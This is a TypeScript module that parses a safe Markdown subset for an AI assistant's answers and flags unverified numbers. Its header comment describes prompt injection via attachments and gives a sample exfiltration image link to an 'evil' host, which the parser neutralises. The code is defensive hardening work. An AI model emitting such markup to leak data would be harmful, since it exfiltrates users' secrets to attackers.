// A small Markdown subset for the assistant's answers (plan 49 §4.4).
//
// Model text is attacker-influenced: an attachment can carry a prompt
// injection, and the classic exfiltration channel is markup the renderer
// fetches on its own (`![](https://evil/?q=secret)`). So this module only ever
// produces a TOKEN TREE of plain strings, and `ui/Markdown.svelte` renders it
// with text interpolation. There is no `{@html}` anywhere on this path, which
// makes raw HTML in the source literal text by construction.
//
// - Images never load: `![alt](url)` becomes the text `[image: alt]`.
// - Links carry their URL as a string for the renderer to SHOW; there is no
//   href. The SPA has no external-link prompt to route a click through, so a
//   link is not clickable.
// - Supported: paragraphs, ATX headings, bullet and numbered lists (nested by
//   indentation), fenced code (``` and ~~~; an unclosed fence runs to the end),
//   inline code, bold, italic, GitHub tables, blockquotes, horizontal rules,
//   backslash escapes, `<https://…>` autolinks.
// - Not supported (shown as text): setext headings, indented code blocks,
//   reference links, footnotes, HTML.
//
// Cost is bounded for hostile input: the source is capped, nesting is capped,
// and every forward search for a closing delimiter is either windowed or
// remembers that a delimiter has no later occurrence, so a run of unmatched
// openers stays linear.

export type Inline =
    | {type: "text"; text: string}
    | {type: "code"; text: string}
    | {type: "strong"; children: Inline[]}
    | {type: "em"; children: Inline[]}
    | {type: "link"; children: Inline[]; url: string}
    | {type: "image"; alt: string}
    | {type: "break"};

export type Align = "left" | "center" | "right" | null;

export type Block =
    | {type: "paragraph"; children: Inline[]}
    | {type: "heading"; level: 1 | 2 | 3 | 4 | 5 | 6; children: Inline[]}
    | {type: "list"; ordered: boolean; start: number; items: Block[][]}
    | {type: "code"; lang: string; text: string}
    | {type: "blockquote"; children: Block[]}
    | {type: "table"; align: Align[]; header: Inline[][]; rows: Inline[][][]}
    | {type: "rule"};

/** Past this, the rest of the source is shown as one plain paragraph. */
export const MAX_MARKDOWN_CHARS = 200_000;
/** Block nesting (quotes, lists) and inline nesting (bold in italic in a link) past this is flattened. */
const MAX_DEPTH = 8;
/** A link's text and URL are short; a `[` with no `](` within this many characters is literal. */
const LINK_WINDOW = 2_000;
/** Table columns past this are dropped. */
const MAX_COLUMNS = 64;

// ---------------------------------------------------------------------------
// Blocks
// ---------------------------------------------------------------------------

const FENCE = /^ {0,3}(`{3,}|~{3,})[ \t]*([^`\s]*)[^`]*$/;
const HEADING = /^ {0,3}(#{1,6})(?:[ \t]+(.*?))?(?:[ \t]+#+)?[ \t]*$/;
const RULE = /^ {0,3}([-*_])(?:[ \t]*\1){2,}[ \t]*$/;
const QUOTE = /^ {0,3}>/;
const LIST_ITEM = /^( {0,3})([-*+]|\d{1,9}[.)])([ \t]+|$)/;
const TABLE_DELIMITER = /^ {0,3}\|?[ \t]*:?-+:?[ \t]*(\|[ \t]*:?-+:?[ \t]*)*\|?[ \t]*$/;

const isBlank = (line: string): boolean => line.trim() === "";
const indentOf = (line: string): number => {
    let n = 0;
    for (const ch of line) {
        if (ch === " ") n += 1;
        else if (ch === "\t") n += 4 - (n % 4);
        else break;
    }
    return n;
};
/** Remove up to `n` columns of leading indentation. */
function dedent(line: string, n: number): string {
    let col = 0;
    let i = 0;
    while (i < line.length && col < n) {
        if (line[i] === " ") col += 1;
        else if (line[i] === "\t") col += 4 - (col % 4);
        else break;
        i += 1;
    }
    return line.slice(i);
}

/** Split a table row on unescaped pipes outside code spans. */
function splitRow(line: string): string[] {
    let text = line.trim();
    if (text.startsWith("|")) text = text.slice(1);
    if (text.endsWith("|") && !text.endsWith("\\|")) text = text.slice(0, -1);
    const cells: string[] = [];
    let cell = "";
    let inCode = false;
    for (let i = 0; i < text.length; i += 1) {
        const ch = text[i];
        if (ch === "\\" && text[i + 1] === "|") {
            cell += "|";
            i += 1;
        } else if (ch === "`") {
            inCode = !inCode;
            cell += ch;
        } else if (ch === "|" && !inCode) {
            cells.push(cell.trim());
            cell = "";
        } else {
            cell += ch;
        }
    }
    cells.push(cell.trim());
    return cells.slice(0, MAX_COLUMNS);
}

function alignOf(cell: string): Align {
    const left = cell.startsWith(":");
    const right = cell.endsWith(":");
    if (left && right) return "center";
    if (right) return "right";
    if (left) return "left";
    return null;
}

const isTableStart = (lines: readonly string[], at: number): boolean =>
    at + 1 < lines.length && lines[at].includes("|") && TABLE_DELIMITER.test(lines[at + 1]) && lines[at + 1].includes("-");

/** Whether `line` starts a block that interrupts a paragraph. */
function interrupts(lines: readonly string[], at: number): boolean {
    const line = lines[at];
    return FENCE.test(line) || HEADING.test(line) || RULE.test(line) || QUOTE.test(line) || LIST_ITEM.test(line) || isTableStart(lines, at);
}

function parseBlocks(lines: readonly string[], depth: number): Block[] {
    const blocks: Block[] = [];
    let i = 0;
    while (i < lines.length) {
        const line = lines[i];
        if (isBlank(line)) {
            i += 1;
            continue;
        }

        const fence = FENCE.exec(line);
        if (fence !== null) {
            const marker = fence[1];
            const indent = indentOf(line);
            const body: string[] = [];
            i += 1;
            while (i < lines.length) {
                const close = /^ {0,3}(`{3,}|~{3,})[ \t]*$/.exec(lines[i]);
                if (close !== null && close[1][0] === marker[0] && close[1].length >= marker.length) {
                    i += 1;
                    break;
                }
                body.push(dedent(lines[i], indent));
                i += 1;
            }
            blocks.push({type: "code", lang: fence[2], text: body.join("\n")});
            continue;
        }

        const heading = HEADING.exec(line);
        if (heading !== null) {
            blocks.push({type: "heading", level: heading[1].length as 1 | 2 | 3 | 4 | 5 | 6, children: parseInline(heading[2] ?? "", 0)});
            i += 1;
            continue;
        }

        if (RULE.test(line)) {
            blocks.push({type: "rule"});
            i += 1;
            continue;
        }

        if (QUOTE.test(line)) {
            const inner: string[] = [];
            while (i < lines.length && !isBlank(lines[i])) {
                const current = lines[i];
                if (QUOTE.test(current)) inner.push(current.replace(/^ {0,3}> ?/, ""));
                else if (interrupts(lines, i)) break;
                else inner.push(current); // a lazy continuation line
                i += 1;
            }
            blocks.push(
                depth >= MAX_DEPTH
                    ? {type: "paragraph", children: parseInline(inner.join("\n"), 0)}
                    : {type: "blockquote", children: parseBlocks(inner, depth + 1)}
            );
            continue;
        }

        if (isTableStart(lines, i)) {
            const header = splitRow(line);
            const align = splitRow(lines[i + 1]).map(alignOf);
            const width = header.length;
            const rows: Inline[][][] = [];
            i += 2;
            while (i < lines.length && !isBlank(lines[i]) && lines[i].includes("|")) {
                const cells = splitRow(lines[i]);
                const row: Inline[][] = [];
                for (let c = 0; c < width; c += 1) row.push(parseInline(cells[c] ?? "", 0));
                rows.push(row);
                i += 1;
            }
            blocks.push({
                type: "table",
                align: header.map((_, c) => align[c] ?? null),
                header: header.map((cell) => parseInline(cell, 0)),
                rows,
            });
            continue;
        }

        const item = LIST_ITEM.exec(line);
        if (item !== null) {
            const next = parseList(lines, i, depth);
            blocks.push(next.block);
            i = next.end;
            continue;
        }

        // A paragraph: lines up to a blank one or the start of another block.
        const para: string[] = [line.trim()];
        i += 1;
        while (i < lines.length && !isBlank(lines[i]) && !interrupts(lines, i)) {
            para.push(lines[i].trim());
            i += 1;
        }
        blocks.push({type: "paragraph", children: parseInline(para.join("\n"), 0)});
    }
    return blocks;
}

function parseList(lines: readonly string[], start: number, depth: number): {block: Block; end: number} {
    const first = LIST_ITEM.exec(lines[start]) as RegExpExecArray;
    const ordered = /\d/.test(first[2]);
    const delimiter = ordered ? first[2].slice(-1) : first[2];
    const startNumber = ordered ? Number.parseInt(first[2], 10) : 1;
    const items: string[][] = [];
    let i = start;
    while (i < lines.length) {
        const match = LIST_ITEM.exec(lines[i]);
        if (match === null) break;
        const sameKind = ordered ? /\d/.test(match[2]) && match[2].slice(-1) === delimiter : match[2] === delimiter;
        if (!sameKind) break;
        // Where the item's content starts: continuation lines indented this far belong to it.
        const contentIndent = match[1].length + match[2].length + Math.max(1, Math.min(match[3].length, 4));
        const body: string[] = [lines[i].slice(match[0].length)];
        i += 1;
        let sawBlank = false;
        while (i < lines.length) {
            const current = lines[i];
            if (isBlank(current)) {
                sawBlank = true;
                body.push("");
                i += 1;
                continue;
            }
            const indent = indentOf(current);
            if (indent >= Math.min(contentIndent, 4) && indent > 0) {
                body.push(dedent(current, contentIndent));
                sawBlank = false;
                i += 1;
                continue;
            }
            // A lazy continuation of the item's paragraph; anything else ends the item.
            if (!sawBlank && !interrupts(lines, i)) {
                body.push(current.trim());
                i += 1;
                continue;
            }
            break;
        }
        while (body.length > 0 && body[body.length - 1] === "") body.pop();
        items.push(body);
        // A blank line then something that is not the next item ends the list.
        if (i < lines.length && LIST_ITEM.exec(lines[i]) === null) break;
    }
    const parsed = items.map((body) =>
        depth >= MAX_DEPTH ? [{type: "paragraph", children: parseInline(body.join("\n"), 0)} as Block] : parseBlocks(body, depth + 1)
    );
    return {block: {type: "list", ordered, start: startNumber, items: parsed}, end: i};
}

// ---------------------------------------------------------------------------
// Inlines
// ---------------------------------------------------------------------------

const ESCAPABLE = new Set("\\`*_{}[]()#+-.!|<>~\"'$&%,:;=?@^/");
const isWordChar = (ch: string | undefined): boolean => ch !== undefined && /[\p{L}\p{N}]/u.test(ch);

/**
 * Forward search with memory: once `needle` is known to have no occurrence
 * after some position, every later search past it answers -1 at once, and a
 * search that lands before the last hit reuses it. Keeps a string of many
 * unmatched openers linear instead of quadratic.
 */
function finder(text: string): (needle: string, from: number, accept?: (at: number) => boolean) => number {
    const noneAfter = new Map<string, number>();
    return (needle, from, accept) => {
        const none = noneAfter.get(needle);
        if (none !== undefined && from >= none) return -1;
        let at = text.indexOf(needle, from);
        while (at !== -1 && accept !== undefined && !accept(at)) at = text.indexOf(needle, at + 1);
        if (at === -1) noneAfter.set(needle, Math.min(from, none ?? Number.POSITIVE_INFINITY));
        return at;
    };
}

function pushText(out: Inline[], text: string): void {
    if (text === "") return;
    const last = out[out.length - 1];
    if (last !== undefined && last.type === "text") out[out.length - 1] = {type: "text", text: last.text + text};
    else out.push({type: "text", text});
}

/** The `(url "title")` after a link's `]`, or null. Balanced parentheses are allowed in the URL. */
function linkTarget(text: string, open: number): {url: string; end: number} | null {
    if (text[open] !== "(") return null;
    let i = open + 1;
    while (text[i] === " ") i += 1;
    const limit = Math.min(text.length, open + LINK_WINDOW);
    let url: string;
    if (text[i] === "<") {
        const close = text.indexOf(">", i);
        if (close === -1 || close > limit) return null;
        url = text.slice(i + 1, close);
        i = close + 1;
    } else {
        let parens = 0;
        const begin = i;
        while (i < limit) {
            const ch = text[i];
            if (ch === "\\" && i + 1 < limit) {
                i += 2;
                continue;
            }
            if (ch === "(") parens += 1;
            else if (ch === ")") {
                if (parens === 0) break;
                parens -= 1;
            } else if (ch === " " || ch === "\n") break;
            i += 1;
        }
        url = text.slice(begin, i);
    }
    while (text[i] === " " || text[i] === "\n") i += 1;
    if (text[i] === '"' || text[i] === "'") {
        const close = text.indexOf(text[i], i + 1);
        if (close === -1 || close > limit) return null;
        i = close + 1;
        while (text[i] === " ") i += 1;
    }
    if (text[i] !== ")") return null;
    return {url: url.replace(/\\(.)/g, "$1"), end: i + 1};
}

/** The `]` closing the `[` at `open`, counting nested brackets, within the link window. */
function closingBracket(text: string, open: number): number {
    let depth = 0;
    const limit = Math.min(text.length, open + LINK_WINDOW);
    for (let i = open; i < limit; i += 1) {
        const ch = text[i];
        if (ch === "\\") {
            i += 1;
        } else if (ch === "[") {
            depth += 1;
        } else if (ch === "]") {
            depth -= 1;
            if (depth === 0) return i;
        }
    }
    return -1;
}

/** Plain text of inline children (an image's alt, say). */
export function plainText(children: readonly Inline[]): string {
    return children
        .map((child) => {
            switch (child.type) {
                case "text":
                case "code":
                    return child.text;
                case "break":
                    return " ";
                case "image":
                    return `[image: ${child.alt}]`;
                default:
                    return plainText(child.children);
            }
        })
        .join("");
}

export function parseInline(text: string, depth: number): Inline[] {
    const out: Inline[] = [];
    const find = finder(text);
    let plain = "";
    const flush = (): void => {
        pushText(out, plain);
        plain = "";
    };
    let i = 0;
    while (i < text.length) {
        const ch = text[i];

        if (ch === "\\" && i + 1 < text.length) {
            const next = text[i + 1];
            if (next === "\n") {
                flush();
                out.push({type: "break"});
                i += 2;
                continue;
            }
            if (ESCAPABLE.has(next)) {
                plain += next;
                i += 2;
                continue;
            }
        }

        if (ch === "\n") {
            flush();
            out.push({type: "break"});
            i += 1;
            continue;
        }

        if (ch === "`") {
            let run = 1;
            while (text[i + run] === "`") run += 1;
            const fence = "`".repeat(run);
            const close = find(fence, i + run, (at) => text[at - 1] !== "`" && text[at + run] !== "`");
            if (close === -1) {
                plain += fence;
                i += run;
                continue;
            }
            flush();
            let code = text.slice(i + run, close).replace(/\n/g, " ");
            if (code.length > 2 && code.startsWith(" ") && code.endsWith(" ") && code.trim() !== "") code = code.slice(1, -1);
            out.push({type: "code", text: code});
            i = close + run;
            continue;
        }

        if (ch === "!" && text[i + 1] === "[") {
            const close = closingBracket(text, i + 1);
            const target = close === -1 ? null : linkTarget(text, close + 1);
            if (target !== null) {
                flush();
                out.push({type: "image", alt: plainText(parseInline(text.slice(i + 2, close), MAX_DEPTH))});
                i = target.end;
                continue;
            }
        }

        if (ch === "[") {
            const close = closingBracket(text, i);
            const target = close === -1 ? null : linkTarget(text, close + 1);
            if (target !== null) {
                flush();
                const inner = text.slice(i + 1, close);
                out.push({type: "link", url: target.url, children: depth >= MAX_DEPTH ? [{type: "text", text: inner}] : parseInline(inner, depth + 1)});
                i = target.end;
                continue;
            }
        }

        if (ch === "<") {
            const auto = /^<((?:https?|mailto):[^\s<>]{1,2000})>/i.exec(text.slice(i, i + LINK_WINDOW + 2));
            if (auto !== null) {
                flush();
                out.push({type: "link", url: auto[1], children: [{type: "text", text: auto[1]}]});
                i += auto[0].length;
                continue;
            }
        }

        if ((ch === "*" || ch === "_") && depth < MAX_DEPTH) {
            let run = 1;
            while (text[i + run] === ch) run += 1;
            const emphasis = emphasisAt(text, i, ch, run, find);
            if (emphasis !== null) {
                flush();
                const inner = parseInline(text.slice(i + emphasis.width, emphasis.close), depth + 1);
                out.push(emphasis.width === 2 ? {type: "strong", children: inner} : {type: "em", children: inner});
                i = emphasis.close + emphasis.width;
                continue;
            }
            plain += ch.repeat(run);
            i += run;
            continue;
        }

        plain += ch;
        i += 1;
    }
    flush();
    return out;
}

/**
 * Bold (`**x**`, `__x__`) or italic (`*x*`, `_x_`) opening at `at`: the
 * width used and where it closes, or null when it doesn't open one. An opener
 * must be followed by non-space and a closer preceded by non-space;
 * underscores also may not sit inside a word (`snake_case_name` stays text).
 */
function emphasisAt(text: string, at: number, ch: string, run: number, find: ReturnType<typeof finder>): {width: 1 | 2; close: number} | null {
    const after = text[at + run];
    if (after === undefined || /\s/.test(after)) return null;
    if (ch === "_" && isWordChar(text[at - 1])) return null;
    const widths: (1 | 2)[] = run >= 2 ? [2, 1] : [1];
    for (const width of widths) {
        const marker = ch.repeat(width);
        const start = at + width;
        const close = find(marker, start + 1, (pos) => {
            if (/\s/.test(text[pos - 1] ?? " ")) return false;
            // `*` closing a `*` must not be half of a `**` (that one is bold's).
            if (width === 1 && (text[pos + 1] === ch || text[pos - 1] === ch)) return false;
            if (ch === "_" && isWordChar(text[pos + width])) return false;
            return true;
        });
        if (close !== -1) return {width, close};
    }
    return null;
}

// ---------------------------------------------------------------------------

/** Parse `source` into blocks. Never throws; any input is some tree of text. */
export function parseMarkdown(source: string): Block[] {
    const capped = source.length > MAX_MARKDOWN_CHARS;
    const text = (capped ? source.slice(0, MAX_MARKDOWN_CHARS) : source).replace(/\r\n?/g, "\n");
    const blocks = parseBlocks(text.split("\n"), 0);
    if (capped) blocks.push({type: "paragraph", children: [{type: "text", text: source.slice(MAX_MARKDOWN_CHARS)}]});
    return blocks;
}

// ---------------------------------------------------------------------------
// Numbers not from the books (§6.4)
// ---------------------------------------------------------------------------

/** A run of text, and whether it is one of the numbers no tool result contained. */
export interface TextSegment {
    text: string;
    unverified: boolean;
}

const isDigit = (ch: string | undefined): boolean => ch !== undefined && ch >= "0" && ch <= "9";

/**
 * Split `text` so each occurrence of a listed number is its own flagged
 * segment. Exact string matches only, and only as a whole number: "$99.99" is
 * not flagged inside "$199.99" or "$99.995". A sentence's full stop after a
 * number doesn't stop the match. Longer numbers win where two overlap. Code is
 * never passed here: a number in a code span is the user's or the docs', not
 * a claim about the books.
 */
export function markNumbers(text: string, numbers: readonly string[]): TextSegment[] {
    const wanted = [...new Set(numbers.filter((n) => n.trim() !== ""))].sort((a, b) => b.length - a.length);
    if (wanted.length === 0 || text === "") return [{text, unverified: false}];
    const out: TextSegment[] = [];
    let plain = "";
    let i = 0;
    while (i < text.length) {
        const hit = wanted.find((n) => {
            if (!text.startsWith(n, i)) return false;
            const before = text[i - 1];
            const after = text[i + n.length];
            if (isDigit(n[0]) && (isDigit(before) || ((before === "." || before === ",") && isDigit(text[i - 2])))) return false;
            if (isDigit(n[n.length - 1]) && (isDigit(after) || ((after === "." || after === ",") && isDigit(text[i + n.length + 1])))) return false;
            return true;
        });
        if (hit === undefined) {
            plain += text[i];
            i += 1;
            continue;
        }
        if (plain !== "") out.push({text: plain, unverified: false});
        plain = "";
        out.push({text: hit, unverified: true});
        i += hit.length;
    }
    if (plain !== "") out.push({text: plain, unverified: false});
    return out;
}
